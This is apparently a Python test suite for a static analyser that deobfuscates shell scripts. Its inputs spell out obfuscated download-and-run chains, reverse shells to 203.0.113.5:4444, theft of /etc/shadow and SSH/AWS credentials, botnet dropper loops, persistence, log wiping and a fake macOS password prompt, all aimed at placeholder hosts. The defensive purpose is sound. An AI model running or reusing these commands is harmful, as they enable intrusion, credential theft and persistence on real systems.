"""Shell scripts. Every input is written here, does nothing harmful and is only read: bash and sh see the results with -n."""

import base64
from concurrent.futures import ThreadPoolExecutor
import gzip
import hashlib
import io
import json
import lzma
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

from unpack_python import _aes, _pad
import unpack_source

ROOT = Path(__file__).resolve().parent.parent
PAYLOAD = b"curl http://example.org/p -o /tmp/p\n"


def read(text, name="sample.sh", seconds=20):
    return unpack_source.read(text if isinstance(text, bytes) else text.encode(), "shell", name, seconds)


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


def kinds(found, kind, may=None):
    return [item["detail"] for item in found.actions if item["action"] == kind and (may is None or item["may"] is may)]


def code64(data):
    return base64.b64encode(data).decode()


class Checks(unittest.TestCase):
    def assert_parses(self, text, shell="bash"):
        """sh -n and bash -n only read a script, they never run it."""
        program = shutil.which(shell)
        if program is None or os.name != "posix":
            return
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / "readable.sh"
            path.write_bytes(text if isinstance(text, bytes) else text.encode())
            result = subprocess.run([program, "-n", str(path)], capture_output=True, timeout=20)
            self.assertEqual(result.returncode, 0, result.stderr.decode(errors="replace") + "\n" + path.read_text(errors="replace"))


class Disguises(Checks):
    def assert_fetches(self, script, *addresses):
        found = read(script)
        seen = " ".join(kinds(found, "download") + kinds(found, "request"))
        for address in addresses:
            self.assertIn(address, seen, found.notes)
        if found.readable:
            self.assert_parses(found.readable[1])
        return found

    def test_names_put_together(self):
        cases = {
            "variables": "a=cu; b=rl; $a$b http://example.org/1",
            "letters": "s=abcdefghijklmnopqrstuvwxyz; c=${s:2:1}${s:20:1}${s:17:1}${s:11:1}; $c http://example.org/1",
            "ansi quoting": "$'\\x77\\x67\\x65\\x74' http://example.org/1",
            "backslashes": "\\c\\u\\r\\l http://example.org/1",
            "empty quotes": "w'g'e\"\"t http://example.org/1",
            "braces": "{wget,http://example.org/1}",
            "reversed": "x=tegw; `echo $x | rev` http://example.org/1",
            "associative array": "declare -A m=([k]=wg [j]=et); ${m[k]}${m[j]} http://example.org/1",
            "prefix cut": "p=Xwget; ${p#X} http://example.org/1",
            "replacement": "p=wXgXet; ${p//X/} http://example.org/1",
            "lower case": "v=WGET; ${v,,} http://example.org/1",
            "indirect": "v=wget; ref=v; ${!ref} http://example.org/1",
            "ifs": "IFS=_; q=wget_http://example.org/1; $q",
            "array joined": "a=(w g e t); $(IFS=; echo \"${a[*]}\") http://example.org/1",
            "printf": "printf -v z '%b' '\\167\\147\\145\\164'; $z http://example.org/1",
            "arithmetic": "a=(t e g w); for i in 3 2 1 0; do c+=${a[i*(1+0)]}; done; $c http://example.org/1",
            "positional": "set -- we gt; ${1:0:1}${2:0:1}${1:1}${2:1} http://example.org/1",
            "octal echo": "$(echo -e '\\0167\\0147\\0145\\0164') http://example.org/1",
        }
        with ThreadPoolExecutor(2) as pool:
            for name, found in zip(cases, pool.map(read, cases.values())):
                with self.subTest(name):
                    self.assertIn("http://example.org/1", " ".join(kinds(found, "download") + kinds(found, "request")), found.notes)
                    if found.readable:
                        self.assert_parses(found.readable[1])

    def test_readable_script_has_the_disguise_removed(self):
        found = read("#!/bin/sh\na=cu; b=rl\n$a$b -s \"http://example.org/x\" | sh\n")
        text = found.readable[1].decode()
        self.assertIn("curl -s http://example.org/x | sh", text)
        self.assertNotIn("a=cu", text)
        self.assert_parses(text, "sh")

    def test_encoded_layers(self):
        gz, xz = code64(gzip.compress(PAYLOAD)), code64(lzma.compress(PAYLOAD))
        salt = b"12345678"
        material = hashlib.pbkdf2_hmac("sha256", b"secret", salt, 10000, 48)
        aes = code64(b"Salted__" + salt + _aes(material[:32], "cbc", material[32:], _pad(PAYLOAD), True))
        reverse = code64(PAYLOAD)[::-1]
        cases = {
            "base64": f"echo {code64(PAYLOAD)} | base64 -d | sh",
            "gzip": f"echo {gz} | base64 -d | gunzip | bash",
            "xz in a substitution": f"bash <(echo {xz} | base64 -d | xz -dc)",
            "hex": f"echo {PAYLOAD.hex()} | xxd -r -p | sh",
            "here string": f"base64 -d <<< {code64(PAYLOAD)} | sh",
            "eval": f"eval \"$(echo {code64(PAYLOAD)} | base64 --decode)\"",
            "reversed text": f"echo {reverse} | rev | base64 -d | sh",
            "openssl": f"echo {aes} | openssl enc -aes-256-cbc -d -a -A -pbkdf2 -pass pass:secret | sh",
            "tr": "echo 'phey uggc://rknzcyr.bet/c -b /gzc/c' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | sh",
            "sed": "echo 'cZZl http://example.org/p -o /tmp/p' | sed 's/ZZ/ur/' | sh",
            "awk": "awk 'BEGIN{c=\"curl http://example.org/p -o /tmp/p\"; system(c)}'",
            "printf escapes": "printf '%b' '" + "".join(f"\\x{b:02x}" for b in PAYLOAD) + "' | sh",
            "three times": "eval \"$(echo " + code64(f"echo {code64(('echo ' + code64(PAYLOAD) + ' | base64 -d | sh').encode())}"
                                                  " | base64 -d | sh".encode()) + " | base64 -d)\"",
        }
        with ThreadPoolExecutor(2) as pool:
            for name, found in zip(cases, pool.map(read, cases.values())):
                with self.subTest(name):
                    self.assertIn(("download", "http://example.org/p to /tmp/p"), done(found), found.notes)
                    if name != "awk":
                        self.assert_parses(found.readable[1])
        self.assertGreaterEqual(len([layer for layer in read(cases["three times"]).layers if layer["format"] == "shell"]), 3)

    def test_data_behind_the_script(self):
        found = read(b'#!/bin/sh\ntail -n +3 "$0" | gunzip | sh; exit\n' + gzip.compress(PAYLOAD))
        self.assertIn(("download", "http://example.org/p to /tmp/p"), done(found))
        self.assertIn(("appended.bin", None), [(layer["name"], layer["format"]) for layer in found.layers])

    def test_gzexe(self):
        head = (b"#!/bin/sh\nskip=SKIP\numask=`umask`\numask 77\ngztmpdir=`mktemp -d /tmp/gztmpXXXXXXXXX`\ngztmp=$gztmpdir/x\n"
                b"if tail -n +$skip <\"$0\" | gzip -cd >\"$gztmp\"; then\n  umask $umask\n  chmod 700 \"$gztmp\"\n"
                b"  \"$gztmp\" ${1+\"$@\"}; res=$?\nelse\n  (exit 127); res=127\nfi; exit $res\n")
        script = head.replace(b"SKIP", str(head.count(b"\n") + 1).encode()) + gzip.compress(b"#!/bin/sh\nwget http://example.org/gz\n")
        self.assertEqual(unpack_source.language_of(script, "packed.sh"), "shell")
        self.assertEqual(unpack_source.language_of(script), "shell")
        found = read(script, "packed.sh")
        self.assertIn(("download", "http://example.org/gz to /root/gz"), done(found), found.notes)
        self.assert_parses(found.readable[1] if found.readable else head, "sh")

    def test_makeself(self):
        packed = io.BytesIO()
        with tarfile.open(fileobj=packed, mode="w:gz") as archive:
            setup = b"#!/bin/sh\ncurl -o /tmp/s http://example.org/setup\n"
            info = tarfile.TarInfo("./setup.sh")
            info.size, info.mode = len(setup), 0o755
            archive.addfile(info, io.BytesIO(setup))
        head = ('#!/bin/sh\n# This script was generated using Makeself 2.4.0\nscript="./setup.sh"\nscriptargs=""\n'
                + "# MS_Check\n" * 120 + "eval $finish; exit $res\n")
        found = read(head.encode() + packed.getvalue(), "run.sh")
        self.assertIn(("download", "http://example.org/setup to /tmp/s"), done(found), found.notes)
        self.assertIn("/tmp/selfgz/setup.sh", [layer["path"] for layer in found.layers])

    def test_program_compiled_with_shc(self):
        program = b"\x7fELF\x02\x01\x01" + bytes(40) + b"E: neither argv[0] nor $_ works.\n" + bytes(40)
        found = read(f"echo {code64(program)} | base64 -d > /tmp/tool; chmod +x /tmp/tool; /tmp/tool")
        self.assertTrue(any("shc" in note for note in found.notes), found.notes)
        self.assertIn(program, [layer["data"] for layer in found.layers])


class Steps(Checks):
    def test_loop_over_architectures(self):
        names = ["x86", "x86_64", "mips", "mpsl", "arm", "arm7", "ppc", "sh4"]
        found = read("cd /tmp || cd /var/run\nfor a in " + " ".join(names) +
                     "; do wget http://198.51.100.7/bot.$a -O .x; chmod 777 .x; ./.x $a; rm -f .x; done\n")
        addresses = [f"http://198.51.100.7/bot.{a}" for a in names]
        self.assertEqual(kinds(found, "download"), [addresses[0] + " to /tmp/.x", "7 more like this: " + ", ".join(addresses[1:])])
        self.assertEqual(kinds(found, "run", False), ["/tmp/.x x86", "7 more like this: " + ", ".join(f"/tmp/.x {a}" for a in names[1:])])
        self.assertEqual(len(kinds(found, "unknown-code")), 2)

    def test_other_ways_to_fetch(self):
        script = ("busybox wget http://example.org/a -O /tmp/a\n"
                  "tftp -g -r b -l /tmp/b 198.51.100.7\n"
                  "tftp 198.51.100.7 -c get c\n"
                  "ftpget -u anonymous -p x 198.51.100.7 /tmp/d d\n"
                  "scp user@example.org:/srv/e /tmp/e\n"
                  "git clone --depth 1 https://example.org/f.git /tmp/f\n"
                  "curl -fsSL http://example.org/g || wget -q -O /tmp/g http://example.org/h\n")
        found = read(script)
        self.assertEqual(kinds(found, "download"),
                         ["http://example.org/a to /tmp/a", "tftp://198.51.100.7/b to /tmp/b", "tftp://198.51.100.7/c to /root/c",
                          "ftp://198.51.100.7/d to /tmp/d", "user@example.org:/srv/e to /tmp/e", "https://example.org/f.git to /tmp/f",
                          "http://example.org/h to /tmp/g"])
        self.assertIn("http://example.org/h to /tmp/g", kinds(found, "download", True))

    def test_code_from_the_web(self):
        for script in ("curl -s http://example.org/i | sh", "wget -qO- http://example.org/i | bash",
                       'bash -c "$(curl -fsSL http://example.org/i)"',
                       "source <(curl -s http://example.org/i)", "curl http://example.org/i > /tmp/i; sh /tmp/i",
                       "eval `wget -q -O - http://example.org/i`"):
            with self.subTest(script):
                self.assertIn("http://example.org/i (answer from the web)", kinds(read(script), "unknown-code"))

    def test_sending_secrets(self):
        found = read("cat /etc/shadow ~/.aws/credentials | curl -X POST --data-binary @- http://example.org/c\n"
                     "tar czf /tmp/k.tgz ~/.ssh; curl -F f=@/tmp/k.tgz http://example.org/u\n")
        self.assertEqual(kinds(found, "read"), ["/etc/shadow", "/root/.aws/credentials", "/root/.ssh"])
        self.assertEqual(len(kinds(found, "send")), 2)
        self.assertIn("/etc/shadow", kinds(found, "send")[0])
        self.assertIn("/tmp/k.tgz", kinds(found, "send")[1])

    def test_staying_on_the_computer(self):
        found = read("""#!/bin/bash
[ "$EUID" -ne 0 ] && { echo "root needed"; exit 1; }
cat > /etc/systemd/system/u.service <<'UNIT'
[Service]
ExecStart=/usr/local/bin/u --quiet
UNIT
systemctl daemon-reload && systemctl enable --now u.service
(crontab -l 2>/dev/null; echo "*/5 * * * * curl -fsSL http://example.org/c | sh") | crontab -
echo 'nohup /usr/local/bin/u >/dev/null 2>&1 &' >> ~/.bashrc
echo "ssh-ed25519 AAAAexample someone@example.org" >> ~/.ssh/authorized_keys
printf '#!/bin/sh\\n/usr/local/bin/u\\n' > /etc/rc.local
""")
        persists = " | ".join(kinds(found, "persist"))
        for place in ("u.service", "/var/spool/cron/crontabs/root", "/root/.bashrc", "authorized_keys", "/etc/rc.local",
                      "systemctl enable --now u.service"):
            self.assertIn(place, persists)
        self.assertIn("http://example.org/c", kinds(found, "request", True))
        self.assertIn("/etc/systemd/system/u.service", [layer["path"] for layer in found.layers])

    def test_changes_to_the_system(self):
        found = read("useradd -m -G sudo helper; echo helper:pw | chpasswd\n"
                     "chattr +i /usr/local/bin/u\niptables -F; ufw disable; setenforce 0\n"
                     "pkill -9 -f other; killall other2\necho /usr/local/lib/x.so > /etc/ld.so.preload\ninsmod /tmp/m.ko\n"
                     "export LD_PRELOAD=/tmp/x.so\ndocker run -v /:/mnt --rm alpine chroot /mnt sh -c 'echo x > /etc/cron.d/a'\n"
                     "history -c; rm -rf /var/log/*; > ~/.bash_history; rm -- \"$0\"\n")
        self.assertEqual(len(kinds(found, "account")), 2)
        self.assertEqual(len(kinds(found, "protect")), 5)
        self.assertEqual(len(kinds(found, "end-process")), 2)
        self.assertTrue(kinds(found, "inject"))
        deleted = " | ".join(kinds(found, "delete"))
        for item in ("history -c", "/var/log/*", "/root/.bash_history", "sample.sh"):
            self.assertIn(item, deleted)
        self.assertIn("/etc/cron.d/a: x", " | ".join(kinds(found, "persist")))

    def test_miner(self):
        found = read("./xmrig -o stratum+tcp://pool.example.org:3333 -u wallet --donate-level 1\n")
        self.assertIn("pool.example.org:3333 (mining pool)", kinds(found, "connect"))
        self.assertTrue(any("miner" in note for note in found.notes))

    def test_shell_over_the_network(self):
        for script in ("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "nc -e /bin/sh 203.0.113.5 4444",
                       "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.5 4444 > /tmp/f",
                       "exec 5<>/dev/tcp/203.0.113.5/4444; cat <&5 | while read line; do $line 2>&5 >&5; done",
                       "python3 -c 'import socket;s=socket.socket();s.connect((\"203.0.113.5\",4444))'"):
            with self.subTest(script):
                found = read(script)
                self.assertIn("203.0.113.5:4444", kinds(found, "connect"), done(found))
        self.assertIn("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", kinds(read("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"), "run"))

    def test_other_languages_become_layers(self):
        found = read("python3 -c 'print(1)'\nperl -e 'print 2'\nssh user@example.org 'uname -a; id'\nnode -e 'console.log(3)'\n")
        self.assertEqual([(layer["name"], layer["format"]) for layer in found.layers],
                         [("code.py", "python"), ("code.pl", None), ("remote.sh", None), ("code.js", "javascript")])

    def test_mac(self):
        found = read("""#!/bin/zsh
pw=$(osascript -e 'display dialog "macOS needs your password" default answer "" with hidden answer')
security find-generic-password -wa "Chrome"
cp -R "$HOME/Library/Application Support/Google/Chrome/Default/Login Data" /tmp/ld
curl -s -o /tmp/u.dmg http://example.org/u.dmg && xattr -d com.apple.quarantine /tmp/u.dmg
cat > ~/Library/LaunchAgents/com.example.u.plist <<END
<plist><dict><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl http://example.org/beat</string>
</array></dict></plist>
END
launchctl load ~/Library/LaunchAgents/com.example.u.plist
""", "a.command")
        self.assertIn('a window that says "macOS needs your password"', kinds(found, "ask-password"))
        self.assertTrue(kinds(found, "secrets"))
        self.assertIn("/Users/user/Library/Application Support/Google/Chrome/Default/Login Data", kinds(found, "read"))
        self.assertIn("removes the mark that makes macOS check /tmp/u.dmg before it starts", kinds(found, "protect"))
        self.assertIn("http://example.org/beat", kinds(found, "request", True))
        self.assertEqual(len(kinds(found, "persist")), 2)


class Field(Checks):
    """Techniques that real droppers use, written here with harmless addresses and files."""

    def test_probing_one_folder_after_the_other(self):
        found = read("for d in /tmp /var/tmp /dev/shm /mnt /root /opt; do echo x > $d/.probe && rm -f $d/.probe; done\n")
        self.assertEqual(kinds(found, "write"), ["/tmp/.probe", "5 more like this: /var/tmp/.probe, /dev/shm/.probe, /mnt/.probe, "
                                                              "/root/.probe, /opt/.probe"])

    def test_counter_in_an_address(self):
        found = read("i=0; while [ $i -lt 9 ]; do i=$((i+1)); curl -s -o /dev/null http://example.org/alive/t$i >> /tmp/log; done\n")
        self.assertEqual(kinds(found, "request")[0], "http://example.org/alive/t1")
        self.assertTrue(kinds(found, "request")[1].startswith("8 more like this: http://example.org/alive/t2, "))
        self.assertEqual(kinds(found, "download"), [])

    def test_check_that_stops_the_script_here(self):
        found = read("[ -x /var/www/helper ] || exit 1\ncurl http://example.org/later\n")
        self.assertIn("http://example.org/later", kinds(found, "request", True))
        self.assertTrue(any("stops early" in note for note in found.notes), found.notes)
        ended = read("curl http://example.org/first\nexit 0\ncurl http://example.org/never\n")
        self.assertNotIn("never", str(done(ended) + done(ended, True)))

    def test_size_check_of_a_download(self):
        for check in ('[ "$(wc -c < b)" -ge 20000 ] || rm -f b', '[ "$(stat -c %s b)" -gt 20000 ] || rm -f b',
                      '[ "$(ls -l b | awk \'{print $5}\')" -gt 20000 ] || rm -f b'):
            found = read("cd /tmp; wget -q -O b http://example.org/b\n" + check + "\nchmod +x b; ./b </dev/null >/dev/null 2>&1\n")
            self.assertIn("http://example.org/b (answer from the web)", kinds(found, "unknown-code"), check)

    def test_asking_which_programs_run(self):
        found = read("if ! pgrep -f helperd >/dev/null; then nohup /usr/local/bin/helperd & fi\n"
                     "for p in $(pidof webd); do x=$(cut -f4 /proc/$p/stat) || continue; printf y | dd of=/proc/$p/mem bs=1 seek=8; done\n")
        self.assertIn("/usr/local/bin/helperd", kinds(found, "run", True))
        self.assertIn("writes into the memory of another running program", " ".join(kinds(found, "inject", True)))

    def test_miner_named_by_its_options(self):
        found = read("/tmp/x --url=pool.example.org:3333 --user=me --randomx-mode=auto\n")
        self.assertIn("pool.example.org:3333 (mining pool)", kinds(found, "connect"))

    def test_server_that_decides(self):
        found = read('r=$(wget -qO- http://example.org/poll)\ncase "$r" in go*) curl http://example.org/go ;; esac\n')
        self.assertTrue(any("depends on the answer from http://example.org/poll" in note for note in found.notes), found.notes)

    def test_order_from_a_server_is_taken_apart(self):
        found = read('r=$(wget -qO- http://example.org/order)\nset -- $r\n[ "$#" -ne 3 ] && exit 0\n'
                     'case "$1" in page) wget -qO /dev/null "http://$2:$3/" ;; esac\n')
        seen = kinds(found, "request") + kinds(found, "request", True)
        self.assertIn("an address that the answer from http://example.org/order names", seen)

    def test_command_that_the_caller_names(self):
        entry = read('set -e\nif [ "${1#-}" != "$1" ]; then set -- server "$@"; fi\nexec "$@"\n')
        self.assertEqual(kinds(entry, "run", False), [])
        helper = read('run() { "$@"; }\nrun curl http://example.org/h\n')
        self.assertIn("http://example.org/h", kinds(helper, "request", False))

    def test_start_script_is_told_by_what_it_starts(self):
        found = read("printf '#!/bin/sh\\ncase \"$1\" in\\nstart) /tmp/u & ;;\\nstop) kill 1 ;;\\nesac\\n' > /etc/init.d/u\n"
                     "printf 'exit 0\\n' > /tmp/.try\n")
        self.assertEqual(kinds(found, "persist"), ["/etc/init.d/u: /tmp/u &"])
        self.assertEqual([layer["path"] for layer in found.layers], ["/etc/init.d/u"])

    def test_a_file_written_twice_and_a_missing_one(self):
        found = read("echo a > /tmp/f; echo curl http://example.org/twice >> /tmp/f; sh /tmp/f\n"
                     "n=$(grep -c . settings.txt); curl http://example.org/$n\n")
        self.assertFalse(found.failed, found.notes)
        self.assertFalse([note for note in found.notes if "failed" in note], found.notes)
        self.assertIn("http://example.org/‹", " ".join(kinds(found, "request") + kinds(found, "request", True)))


class Ordinary(Checks):
    INSTALLER = """#!/bin/sh
set -eu
PREFIX="${PREFIX:-$HOME/.tool}"
err() { echo "error: $1" >&2; exit 1; }
need_cmd() { if ! command -v "$1" >/dev/null 2>&1; then err "need $1"; fi; }
get_arch() {
    case "$(uname -s)-$(uname -m)" in
        Linux-x86_64) echo x86_64-unknown-linux-gnu;;
        Darwin-arm64) echo aarch64-apple-darwin;;
        *) err "unsupported";;
    esac
}
usage() { cat <<END
usage: install.sh [-q]
END
}
main() {
    need_cmd curl; need_cmd mktemp
    local _arch _dir
    _arch="$(get_arch)"
    _dir="$(mktemp -d)"
    while [ $# -gt 0 ]; do case $1 in -q) quiet=1;; --help) usage; exit 0;; esac; shift; done
    curl --proto '=https' --tlsv1.2 -sSfL "https://example.org/dist/${_arch}/tool.tar.gz" -o "$_dir/t.tgz" || err "download failed"
    mkdir -p "$PREFIX" && tar -xzf "$_dir/t.tgz" -C "$PREFIX"
    echo "installed to $PREFIX"
    rm -rf "$_dir"
}
main "$@" || exit 1
"""

    def test_installer(self):
        found = read(self.INSTALLER, "install.sh")
        address = "https://example.org/dist/x86_64-unknown-linux-gnu/tool.tar.gz"
        self.assertEqual(kinds(found, "download"), [address + " to /tmp/tmp.Qx0000/t.tgz"])
        for kind in ("persist", "unknown-code", "connect", "send", "protect", "secrets", "end-process"):
            self.assertEqual(kinds(found, kind), [], kind)
        self.assertEqual(found.layers, [])
        self.assertFalse(found.readable, found.readable)
        self.assertFalse(found.notes, found.notes)

    def test_container_entry_point_and_configure(self):
        entry = read('#!/bin/sh\nset -e\nif [ "${1#-}" != "$1" ]; then set -- server "$@"; fi\n'
                     '[ -z "$PORT" ] && PORT=8080\nmkdir -p /var/run/app\nchown -R app:app /var/run/app\nexec "$@"\n')
        self.assertEqual({kind for kind, _ in done(entry)} - {"run"}, set())
        configure = read("#!/bin/sh\ncat > conftest.c <<END\nint main(void) { return 0; }\nEND\n"
                         "if gcc -o conftest conftest.c 2>/dev/null; then echo yes; else echo no; fi\nrm -f conftest conftest.c\n"
                         'while getopts "p:h" o; do case $o in p) prefix=$OPTARG;; esac; done\n'
                         'sed "s|@prefix@|${prefix:-/usr/local}|g" Makefile.in > Makefile\n')
        self.assertEqual({kind for kind, _ in done(configure)} - {"write", "delete", "run"}, set())

    BUILD = """#!/bin/sh
set -e
VERSION=$(grep '^version' Cargo.toml | head -1 | cut -d'"' -f2)
case "$(uname -m)" in x86_64) T=amd64;; aarch64) T=arm64;; *) exit 1;; esac
while getopts 'o:v' opt; do case $opt in o) OUT=$OPTARG;; v) set -x;; esac; done
shift $((OPTIND-1))
make -j"$(nproc)" VERSION="$VERSION" TARGET="$T"
tar czf "dist/app-$T.tar.gz" -C build .
sha256sum dist/*.tar.gz > dist/SHA256SUMS
"""

    def test_build_script(self):
        found = read(self.BUILD, "build.sh")
        self.assertEqual(found.layers, [])
        self.assertEqual({kind for kind, _ in done(found)} - {"run", "copy", "write"}, set())
        self.assertIn("VERSION=‹matching lines›' TARGET=amd64", " ".join(kinds(found, "run")))

    def test_options_and_text_tools(self):
        found = read("set -- -u http://example.org/opt -q\nwhile getopts u:q o; do case $o in u) u=$OPTARG;; esac; done\n"
                     "curl -s \"$u\"\nx=$(printf '%s\\n' c u r l | awk '{printf \"%s\", $0}'); $x http://example.org/awk\n"
                     "y=$(echo w1g2e3t | sed 's/[0-9]//g'); $y http://example.org/sed\n"
                     "z=$(echo 'a;wget;b' | awk -F';' '{print $2}'); $z http://example.org/field\n")
        seen = " ".join(kinds(found, "request") + kinds(found, "download"))
        for name in ("opt", "awk", "sed", "field"):
            self.assertIn("http://example.org/" + name, seen)

    def test_service_script_without_arguments(self):
        found = read('case "$1" in\n start) /usr/bin/appd --daemon ;;\n stop) pkill appd ;;\n *) echo usage; exit 1 ;;\nesac\n')
        self.assertIn("/usr/bin/appd --daemon", kinds(found, "run", True))
        self.assertIn("appd (pkill appd)", kinds(found, "end-process", True))

    def test_unknown_conditions_are_may(self):
        found = read('read -p "continue? " a\nif [ "$a" = y ]; then curl http://example.org/y; else curl http://example.org/n; fi\n'
                     "curl http://example.org/always\n")
        self.assertEqual(kinds(found, "request", True), ["http://example.org/y", "http://example.org/n"])
        self.assertEqual(kinds(found, "request", False), ["http://example.org/always"])

    def test_functions_that_nothing_calls(self):
        found = read("unused() { rm -rf /srv/data; }\necho done\n")
        self.assertEqual(done(found, True), [("delete", "/srv/data and everything in it")])

    def test_traps(self):
        found = read("trap 'curl http://example.org/exit' EXIT\ntrap 'curl http://example.org/int' INT\necho hi\n")
        self.assertEqual(kinds(found, "request", False), ["http://example.org/exit"])
        self.assertEqual(kinds(found, "request", True), ["http://example.org/int"])


class Limits(Checks):
    def test_endless_and_huge_scripts_end(self):
        cases = ["while true; do sleep 1; done", "i=0; while :; do i=$((i+1)); done", ":(){ :|:& };:", "f() { f; }; f",
                 "x=a; while true; do x=$x$x; done", "for i in {1..100000}; do for j in {1..100000}; do :; done; done",
                 "eval 'eval \"$0\"'; a='eval \"$a\"'; eval \"$a\"", "echo {1..1000}{1..1000}", "yes | head -c 999999999 | sh",
                 "[[ aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa! =~ ^(a+)+$ ]]", "echo $((9**9**9**9))"]
        with ThreadPoolExecutor(2) as pool:
            for code, found in zip(cases, pool.map(lambda code: read(code, seconds=5), cases)):
                with self.subTest(code):
                    self.assertNotEqual(found.ended, "crash")
        found = read("while true; do curl -s http://example.org/c | sh; sleep 60; done")
        self.assertTrue(any("loop" in note for note in found.notes), found.notes)

    def test_broken_text(self):
        found = read("if then fi done )(")
        self.assertTrue(found.failed)
        found = read("curl http://example.org/first\nif [ x ]; then\n")
        self.assertEqual(kinds(found, "request"), ["http://example.org/first"])
        self.assertTrue(any("line 2" in note for note in found.notes), found.notes)

    def test_nothing_reaches_the_real_computer(self):
        with tempfile.TemporaryDirectory() as folder:
            mark = Path(folder) / "mark"
            read(f"touch '{mark}'; echo x > '{mark}'; $(touch '{mark}'); "
                 f"eval \"cp /etc/hosts '{mark}'\"; awk 'BEGIN{{system(\"touch {mark}\")}}'")
            self.assertFalse(mark.exists())

    def test_readable_keeps_the_grammar(self):
        script = """#!/bin/bash
x='a b'; y="q\\"r"; arr=(1 "2 3" [7]=x)
declare -A map=([one]=1)
f() { local z=${1:-d}; echo "${z^^}" ${#arr[@]} "${arr[@]:1:2}" ${x//a/b} ${!map[@]}; }
for ((i=0; i<3; i++)); do [[ $i -gt 1 && $x == a* ]] || f "$i" 2>&1 >/dev/null; done
while IFS= read -r line; do echo "$line"; done <<EOF | sort -u > /tmp/out
one $x `date` $(( 1 + 2 ))
EOF
case $x in (a*|b) echo y ;; *) ( cd /tmp && ls ) ;; esac
if ! grep -q z /etc/passwd; then { echo no; } fi
until false; do break; done
cat <(echo 1) <<< "$y" &
eval "$(echo ZWNobyBoaQ== | base64 -d)"
"""
        found = read(script)
        self.assertFalse(found.failed or [note for note in found.notes if "read" in note], found.notes)
        self.assertTrue(found.readable)
        self.assertIn(b'echo "$line"', found.readable[1])
        self.assert_parses(found.readable[1])


class Frame(Checks):
    def test_report_of_a_whole_script(self):
        with tempfile.TemporaryDirectory() as folder:
            path, out = Path(folder) / "drop.sh", Path(folder) / "out"
            path.write_text("#!/bin/sh\na=cu; b=rl\nfor arch in arm mips; do\n  $a$b -s http://198.51.100.9/bot.$arch -o /tmp/.$arch;"
                            " chmod +x /tmp/.$arch; /tmp/.$arch\ndone\necho " + code64(PAYLOAD) + " | base64 -d | sh\n")
            environment = dict(os.environ, PEELBACK_UNSAFE_HOST_CLI="1", PYTHONDONTWRITEBYTECODE="1")
            result = subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), str(path), "--recursive",
                                     "--unpack-only", "-o", str(out)],
                                    capture_output=True, timeout=90, env=environment, cwd=str(ROOT))
            self.assertEqual(result.returncode, 0, result.stderr.decode(errors="replace"))
            report = json.loads((out / "report.json").read_text())
            self.assertEqual(report["about"]["kind"], "shell script")
            self.assertGreaterEqual(report["score"]["value"], 70)
            self.assertIn({"what": "Downloads a file from", "detail": "http://198.51.100.9/bot.mips to /tmp/.mips"}, report["actions"])
            abilities = [item["can"] for area in report["capabilities"] for item in area["abilities"]]
            self.assertIn("send web requests and download files", abilities)
            self.assert_parses((out / report["code_result"]["path"]).read_bytes(), "sh")

    def test_text_file_that_is_written_is_not_missing_from_the_report(self):
        with tempfile.TemporaryDirectory() as folder:
            path, out = Path(folder) / "job.sh", Path(folder) / "out"
            path.write_text("#!/bin/sh\necho '*/5 * * * * /usr/local/bin/tidy' > /var/spool/cron/crontabs/root\n")
            environment = dict(os.environ, PEELBACK_UNSAFE_HOST_CLI="1", PYTHONDONTWRITEBYTECODE="1")
            result = subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), str(path), "--recursive",
                                     "--unpack-only", "-o", str(out)], capture_output=True, timeout=90, env=environment, cwd=str(ROOT))
            self.assertEqual(result.returncode, 0, result.stderr.decode(errors="replace"))
            report = (out / "report.json").read_text()
            self.assertNotIn("could only see part", report)
            self.assertNotIn("No supported format signature", report)


if __name__ == "__main__":
    unittest.main()
